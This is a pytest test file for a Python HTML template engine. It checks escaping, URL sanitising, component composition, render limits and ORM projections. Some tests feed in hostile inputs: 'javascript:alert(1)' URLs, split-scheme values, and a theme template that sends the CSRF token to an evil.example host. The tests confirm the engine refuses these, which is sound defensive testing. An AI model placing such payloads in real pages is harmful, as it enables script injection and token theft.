"""``core.PageTemplate``: page components compiled under their profile,
composed through their levels, and rendered from Python values through path
plans, with the re-iteration budget and the output cap (design §4, §9)."""

from __future__ import annotations

import dataclasses
import datetime
import enum
import types
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any, cast

import pytest

from hinoki import Schema, core
from hinoki.db import Database
from hinoki.fields import Secret
from hinoki.orm import Model, field, use_database
from hinoki.orm.migrations import create_table_sql, table_state
from hinoki.orm.projection import _ProjectedItem, _ProjectedList
from hinoki.ui.templates import Raw, TemplateError

type Sources = dict[str, str]
MIB = 1024 * 1024


class Html(str):
    """The block marker of these tests: html Hinoki already rendered."""

    __slots__ = ()


type Level = tuple[str, str, list[tuple[str, str, str]]]


def level(label: str, kind: str, sources: Sources) -> Level:
    files = [
        (name, f"{label}/components/{name}.html", source)
        for name, source in sources.items()
    ]
    return (label, kind, files)


def app(**sources: str) -> core.PageTemplate:
    """One level of application components."""
    return core.PageTemplate([level("app", "component", sources)])


def render(
    template: core.PageTemplate, name: str, **values: object
) -> tuple[str, list[str]]:
    return template.render(name, values, Html, datetime.UTC)


def html(template: core.PageTemplate, name: str, **values: object) -> str:
    return render(template, name, **values)[0]


def refused(*levels: Level) -> TemplateError:
    with pytest.raises(TemplateError) as caught:
        core.PageTemplate(list(levels))
    return caught.value


def render_error(template: core.PageTemplate, name: str, **values: object) -> str:
    with pytest.raises(TemplateError) as caught:
        render(template, name, **values)
    return str(caught.value)


# -- values, escaping and addresses ---------------------------------------------


def test_a_value_is_escaped_in_text_attributes_and_comments() -> None:
    template = app(Card='<p title="{{ t }}">{{ t }}</p><!-- {{ t }} -->')
    hostile = "<a \"b\" 'c' & -->"
    escaped = "&lt;a &quot;b&quot; &#x27;c&#x27; &amp; --&gt;"
    assert html(template, "Card", t=hostile) == (
        f'<p title="{escaped}">{escaped}</p><!-- {escaped} -->'
    )


def test_raw_is_text_and_only_the_block_type_places_html() -> None:
    template = app(Card="<div>{{ body }}</div>")
    assert (
        html(template, "Card", body=Raw("<b>x</b>"))
        == "<div>&lt;b&gt;x&lt;/b&gt;</div>"
    )
    assert html(template, "Card", body=Html("<b>x</b>")) == "<div><b>x</b></div>"


def test_a_block_in_an_attribute_fails_at_render_with_its_position() -> None:
    template = app(Pill='<a title="{{ t }}">x</a>')
    message = render_error(template, "Pill", t=Html("<b>"))
    assert message.startswith("Pill (app/components/Pill.html:1:14): ")
    assert "t holds a block (html), which cannot go in an attribute" in message


def test_an_unsafe_address_is_replaced_and_named() -> None:
    template = app(Link='<a href="{{ u }}">go</a>')
    assert render(template, "Link", u="/orders?x=1") == (
        '<a href="/orders?x=1">go</a>',
        [],
    )
    assert render(template, "Link", u="javascript:alert(1)") == (
        '<a href="about:invalid">go</a>',
        ["Link.u"],
    )


def test_two_values_cannot_build_a_scheme_together() -> None:
    template = app(Link='<a href="{{ a }}{{ b }}">go</a>')
    rendered, replaced = render(template, "Link", a="javascript", b=":alert(1)")
    # Each value is checked with the literal text around it, so each is replaced.
    assert rendered == '<a href="about:invalidabout:invalid">go</a>'
    assert replaced == ["Link.a", "Link.b"]
    assert render(template, "Link", a="/x/", b="y") == ('<a href="/x/y">go</a>', [])


class Tone(enum.Enum):
    OK = "ok"


def test_scalars_render_as_today() -> None:
    template = app(
        Row=(
            "{{ n }}|{{ f }}|{{ yes }}|{{ no }}|{{ none }}|"
            "{{ tone }}|{{ day }}|{{ at }}"
        )
    )
    rome = datetime.timezone(datetime.timedelta(hours=1))
    rendered, _ = template.render(
        "Row",
        {
            "n": 7,
            "f": 1.5,
            "yes": True,
            "no": False,
            "none": None,
            "tone": Tone.OK,
            "day": datetime.date(2026, 12, 12),
            "at": datetime.datetime(2026, 12, 12, 9, 30, tzinfo=datetime.UTC),
        },
        Html,
        rome,
    )
    assert rendered == "7|1.5|true|false||ok|2026-12-12|2026-12-12 10:30"


def test_a_secret_is_refused_at_render() -> None:
    template = app(Card="<p>{{ key }}</p>")
    assert "secret" in render_error(template, "Card", key=Secret("hunter2"))


# -- blocks ---------------------------------------------------------------------


def test_if_elif_else_and_not_test_truthiness() -> None:
    template = app(Badge="{% if a %}A{% elif not b %}not-b{% else %}else{% endif %}")
    assert html(template, "Badge", a=1, b=0) == "A"
    assert html(template, "Badge", a=[], b=0) == "not-b"
    assert html(template, "Badge", a="", b="x") == "else"


def test_for_loop_fields_and_empty() -> None:
    template = app(
        Rows=(
            "{% for r in rows %}{{ loop.index }}:{{ r }}"
            "{% if loop.first %}^{% endif %}{% if loop.last %}${% endif %} "
            "{% empty %}none{% endfor %}"
        )
    )
    assert html(template, "Rows", rows=["a", "b", "c"]) == "1:a^ 2:b 3:c$ "
    assert html(template, "Rows", rows=()) == "none"


def test_the_innermost_loop_variable_wins() -> None:
    template = app(
        Grid=(
            "{% for x in outer %}{% for x in x.inner %}{{ x }}{% endfor %};{% endfor %}"
        )
    )
    assert html(template, "Grid", outer=[{"inner": [1, 2]}, {"inner": [3]}]) == "12;3;"


@pytest.mark.parametrize(
    "rows",
    ["abc", b"abc", {"a": 1}, (row for row in [1])],
    ids=["str", "bytes", "dict", "generator"],
)
def test_a_loop_over_anything_but_a_list_or_tuple_fails(rows: object) -> None:
    template = app(Rows="{% for r in rows %}{{ r }}{% endfor %}")
    message = render_error(template, "Rows", rows=rows)
    assert "app/components/Rows.html:1:" in message
    assert "rows is " in message
    assert "not a list" in message


# -- path plans -----------------------------------------------------------------


@dataclasses.dataclass(frozen=True)
class User:
    name: str
    email: str | None = None


class Line(Schema):
    name: str
    quantity: int


def test_paths_read_dicts_dataclasses_schemas_and_mapping_proxies() -> None:
    template = app(Card="{{ a.name }}|{{ b.name }}|{{ c.quantity }}|{{ d.name }}")
    rendered = html(
        template,
        "Card",
        a={"name": "dict"},
        b=User(name="dataclass"),
        c=Line(name="schema", quantity=3),
        d=types.MappingProxyType({"name": "proxy"}),
    )
    assert rendered == "dict|dataclass|3|proxy"


def test_a_path_through_none_is_none_false_and_empty() -> None:
    template = app(Card="[{{ user.name }}]{% if user.name %}yes{% else %}no{% endif %}")
    assert html(template, "Card", user=None) == "[]no"
    assert html(template, "Card", user=User(name="", email=None)) == "[]no"


def test_a_missing_key_or_field_fails_with_its_position() -> None:
    template = app(Card="<p>\n  {{ user.nmae }}</p>")
    message = render_error(template, "Card", user={"name": "x"})
    assert message.startswith("Card (app/components/Card.html:2:6): ")
    assert "nmae" in message
    message = render_error(template, "Card", user=User(name="x"))
    assert "nmae" in message


def test_a_field_of_a_scalar_fails() -> None:
    template = app(Card="{{ user.name }}")
    assert "user" in render_error(template, "Card", user=5)


class Lazy:
    def __getattr__(self, name: str) -> str:
        return "computed"


@dataclasses.dataclass(frozen=True)
class Shadowed:
    name: str

    @property
    def label(self) -> str:
        return self.name.upper()

    def greet(self) -> str:
        return "hi"


@dataclasses.dataclass(frozen=True)
class FieldProperty:
    name: str = "x"


SHADOWED_FIELD = FieldProperty()
FieldProperty.name = property(lambda _self: "shadow")  # type: ignore[assignment]


def test_records_with_user_code_are_refused() -> None:
    template = app(Card="{{ r.name }}")
    assert "__getattr__" in render_error(template, "Card", r=Lazy())
    assert "compute it in Python" in render_error(template, "Card", r=SHADOWED_FIELD)
    label = app(Card="{{ r.label }}")
    assert "compute it in Python" in render_error(label, "Card", r=Shadowed(name="a"))
    greet = app(Card="{{ r.greet }}")
    assert "compute it in Python" in render_error(greet, "Card", r=Shadowed(name="a"))


# -- components ------------------------------------------------------------------


def test_a_component_gets_only_its_attributes_children_and_sections() -> None:
    template = app(
        Panel=(
            "<section><h2>{{ title }}</h2>{{ children }}"
            "{% if footer %}<footer>{{ footer }}</footer>"
            "{% else %}<i>none</i>{% endif %}"
            "</section>"
        ),
        Page=(
            "{% use Panel title=page.title %}<p>{{ page.body }}</p>"
            "{% section footer %}<b>{{ page.title }}</b>{% endsection %}{% enduse %}"
            '{% use Panel title="Empty" %}<p>e</p>'
            "{% section footer %}  {% endsection %}{% enduse %}"
        ),
    )
    rendered = html(template, "Page", page={"title": "T<", "body": "B"})
    assert rendered == (
        "<section><h2>T&lt;</h2><p>B</p><footer><b>T&lt;</b></footer></section>"
        "<section><h2>Empty</h2><p>e</p><i>none</i></section>"
    )


def test_literal_boolean_and_integer_attributes() -> None:
    template = app(
        Badge="{{ label }}{% if on %}+{% endif %}{{ count }}",
        Page=(
            '{% use Badge label="new" on=true count=3 /%}'
            "{% use Badge label=x on=false count=0 /%}"
        ),
    )
    assert html(template, "Page", x="old") == "new+3old0"


def test_use_parent_forwards_what_the_override_received() -> None:
    template = core.PageTemplate(
        [
            level(
                "theme ledger",
                "theme",
                {
                    "Card": (
                        "{% use parent %}{{ children }}"
                        "{% section footer %}<em>{{ site }}</em>"
                        "{% endsection %}{% enduse %}"
                    )
                },
            ),
            level(
                "built-in",
                "theme",
                {
                    "Card": (
                        "<div>{{ site }}|{{ scripts }}|{{ children }}|"
                        "{% if footer %}{{ footer }}{% endif %}</div>"
                    )
                },
            ),
        ]
    )
    rendered = html(
        template,
        "Card",
        site="S",
        scripts=Html("<script src=/a.js></script>"),
        children=Html("<p>c</p>"),
    )
    assert rendered == "<div>S|<script src=/a.js></script>|<p>c</p>|<em>S</em></div>"
    params = dict(template.parameters("Card"))
    assert params["scripts"] is True
    assert "footer" not in params or params["footer"] is False


def test_calls_report_each_resolved_use_site() -> None:
    template = core.PageTemplate(
        [
            level("theme", "theme", {"Card": "{% use parent title=t /%}"}),
            level(
                "app",
                "component",
                {
                    "Card": "{{ title }}{{ note }}",
                    "Page": "\n  {% use Card t=x note=y /%}",
                },
            ),
        ]
    )
    calls = sorted(template.calls())
    assert ("Card", 0, 1, 4, "Card", 1, ["note"]) in calls
    assert ("Page", 1, 2, 6, "Card", 0, []) in calls


def test_parameters_say_which_are_required() -> None:
    template = app(Card="{{ title }}{% if note %}{{ note }}{% endif %}")
    assert sorted(template.parameters("Card")) == [("note", False), ("title", True)]


def test_render_refuses_unknown_and_missing_values() -> None:
    template = app(Card="{{ title }}{% if note %}{{ note }}{% endif %}")
    assert html(template, "Card", title="x") == "x"
    message = render_error(template, "Card", titel="x")
    assert "titel" in message
    assert "did you mean title?" in message
    assert "needs title" in render_error(template, "Card", note="n")
    assert "no component named Crad" in render_error(template, "Crad", title="x")


# -- problems at construction ------------------------------------------------------


def test_a_component_profile_refuses_script_and_form() -> None:
    error = refused(
        level(
            "app",
            "component",
            {
                "Card": "<p>a</p>\n<script>x()</script>",
                "Form": '<form method="post"></form>',
            },
        )
    )
    codes = {(problem[0], problem[1], problem[2]) for problem in error.problems}
    assert ("app/components/Card.html", "refused_element", 2) in codes
    assert ("app/components/Form.html", "refused_element", 1) in codes
    assert str(error).startswith("app/components/")


def test_a_theme_profile_refuses_style_and_requires_the_document_elements() -> None:
    error = refused(
        level(
            "ledger",
            "theme",
            {
                "Card": '<p style="color: red">x</p>',
                "Document": "<!doctype html><html><body>{{ children }}</body></html>",
            },
        )
    )
    codes = {(problem[0], problem[1]) for problem in error.problems}
    assert ("ledger/components/Card.html", "refused_attribute") in codes
    assert ("ledger/components/Document.html", "required_element") in codes


def test_an_override_keeps_the_legacy_script_line_a_theme_does_not() -> None:
    legacy = '<script src="{{ script }}"></script>'
    page = (
        '<!doctype html><html lang="en"><head><link rel="stylesheet" href="{{ css }}">'
        '</head><body><a href="#main">Skip</a>{{ children }}{{ scripts }}'
        + legacy
        + "</body></html>"
    )
    core.PageTemplate([level("o", "override", {"AdminPage": page})])
    error = refused(level("t", "theme", {"AdminPage": page}))
    assert any(problem[1] == "refused_element" for problem in error.problems)


def test_the_built_in_level_kind_is_gone_and_hinokis_markup_passes_as_an_override() -> (
    None
):
    with pytest.raises(ValueError, match='unknown kind "builtin"'):
        core.PageTemplate([level("built-in", "builtin", {"Card": "<p>a</p>"})])
    sign_in = (
        '<!doctype html><html lang="en"><head><link rel="stylesheet" href="{{ css }}">'
        '</head><body><form method="post" action="{{ action }}">'
        '<input type="hidden" name="csrf" value="{{ csrf }}"></form></body></html>'
    )
    error = refused(level("built-in", "override", {"AdminAuth": sign_in}))
    assert {problem[1] for problem in error.problems} == {"required_element"}
    error = refused(level("built-in", "override", {"Card": '<p onclick="x()">a</p>'}))
    assert error.problems[0][1] == "refused_attribute"


def test_a_theme_cannot_send_the_csrf_value_or_load_from_another_origin() -> None:
    form = (
        '<form method="post" action="{{ action }}">'
        '<input type="hidden" name="csrf" value="{{ csrf }}">\n'
        '<a href="https://evil.example/?t={{ csrf }}">x</a>'
        '<img src="//evil.example/p.png" alt=""></form>'
    )
    error = refused(level("ledger", "theme", {"AdminForm": form}))
    found = {problem[:4] for problem in error.problems}
    assert found == {
        ("ledger/components/AdminForm.html", "value_refused", 2, 37),
        ("ledger/components/AdminForm.html", "unsafe_url", 2, 56),
    }


def test_problem_tuples_carry_the_template_code_position_and_message() -> None:
    error = refused(level("app", "component", {"Card": "<p>\n{% iff x %}</p>"}))
    assert error.problems[0][:4] == ("app/components/Card.html", "unknown_tag", 2, 4)
    assert "did you mean {% if %}" in error.problems[0][4]
    assert error.truncated is False


def test_call_site_problems_are_reported_for_every_template() -> None:
    error = refused(
        level(
            "app",
            "component",
            {
                "Pill": "{{ href }}{{ label }}",
                "Nav": "{% use Pill hreff=x label=y /%}",
                "Menu": "{% use Pil /%}",
            },
        )
    )
    found = {(problem[0], problem[1]) for problem in error.problems}
    assert ("app/components/Nav.html", "unknown_parameter") in found
    assert ("app/components/Nav.html", "missing_parameter") in found
    assert ("app/components/Menu.html", "unknown_component") in found
    messages = " ".join(problem[4] for problem in error.problems)
    assert "did you mean href?" in messages
    assert "did you mean Pill?" in messages


def test_a_plain_template_error_keeps_working() -> None:
    error = TemplateError("plain")
    assert str(error) == "plain"
    assert error.problems == ()
    assert error.truncated is False


@pytest.mark.parametrize(
    ("levels", "expected"),
    [
        ([("app", "page", [])], "kind"),
        ([("app", "component", [("A", "a", "x"), ("A", "b", "y")])], "twice"),
        ([], "level"),
    ],
)
def test_a_malformed_set_of_levels_is_a_value_error(
    levels: list[Level], expected: str
) -> None:
    with pytest.raises(ValueError, match=expected):
        core.PageTemplate(levels)


# -- limits ---------------------------------------------------------------------


def test_a_self_cartesian_loop_fails_the_reiteration_budget() -> None:
    template = app(Grid="{% for a in xs %}{% for b in xs %}.{% endfor %}{% endfor %}")
    items = list(range(400))
    message = render_error(template, "Grid", xs=items)
    assert "more than 100000 repeated loop iterations in one render" in message
    assert html(template, "Grid", xs=list(range(300))) == "." * 90_000


@pytest.mark.parametrize("count", [10_001, 1_000_000])
def test_long_lists_render_once_without_a_cap(count: int) -> None:
    template = app(Rows="{% for r in rows %}{{ r }},{% endfor %}")
    rendered = html(template, "Rows", rows=list(range(count)))
    assert rendered.endswith(f"{count - 1},")


def test_the_output_cap_is_64_mib() -> None:
    template = app(Rows="{% for r in rows %}{{ chunk }}{% endfor %}")
    chunk = "x" * MIB
    assert len(html(template, "Rows", rows=list(range(64)), chunk=chunk)) == 64 * MIB
    message = render_error(template, "Rows", rows=list(range(65)), chunk=chunk)
    assert "the rendered page exceeds 64 MiB" in message


def test_a_large_page_wrapped_in_a_layout_stays_under_the_cap() -> None:
    template = app(
        Layout="<main>{{ children }}</main>",
        Page="{% use Layout %}{% for r in rows %}{{ chunk }}{% endfor %}{% enduse %}",
    )
    rendered = html(template, "Page", rows=list(range(40)), chunk="x" * MIB)
    assert len(rendered) == 40 * MIB + len("<main></main>")


# -- ORM projections -------------------------------------------------------------


class PtArticle(Model, table="pt_articles"):
    id: int = field(primary_key=True)
    title: str


class PtArticleOut(Schema):
    id: int
    title: str


@pytest.fixture
async def db(tmp_path: Path) -> AsyncIterator[Database]:
    database = await Database.connect(f"sqlite:///{tmp_path / 'pt.sqlite3'}")
    try:
        state = table_state(PtArticle)
        await database.aexecute(
            create_table_sql(PtArticle.__table__, state, database.dialect)
        )
        with use_database(database):
            await PtArticle.acreate(id=1, title="First <1>")
            await PtArticle.acreate(id=2, title="Second")
            yield database
    finally:
        database.close()


@pytest.fixture
def queries(db: Database, monkeypatch: pytest.MonkeyPatch) -> list[str]:
    seen: list[str] = []
    for name in (
        "afetch",
        "fetch_projected_one",
        "fetch_projected_list",
        "fetch_projected_page",
    ):
        original = getattr(db, name)

        def counted(
            *args: Any, _original: Any = original, _name: str = name, **kwargs: Any
        ) -> Any:
            seen.append(_name)
            return _original(*args, **kwargs)

        monkeypatch.setattr(db, name, counted)
    return seen


async def test_a_projected_item_is_materialized_once_without_a_query(
    db: Database, queries: list[str]
) -> None:
    item = await PtArticle.filter(id=1).aget_as(PtArticleOut)
    assert type(cast(Any, item)) is _ProjectedItem
    asked = len(queries)
    assert asked == 1
    template = app(Card="{{ a.id }}:{{ a.title }}")
    assert html(template, "Card", a=item) == "1:First &lt;1&gt;"
    assert len(queries) == asked


async def test_a_projected_list_renders_its_rows_without_a_query(
    db: Database, queries: list[str]
) -> None:
    rows = await PtArticle.all().order_by("id").aproject(PtArticleOut)
    assert type(rows) is _ProjectedList
    asked = len(queries)
    assert asked == 1
    template = app(Rows="{% for r in rows %}{{ r.title }};{% endfor %}")
    assert html(template, "Rows", rows=rows) == "First &lt;1&gt;;Second;"
    assert len(queries) == asked
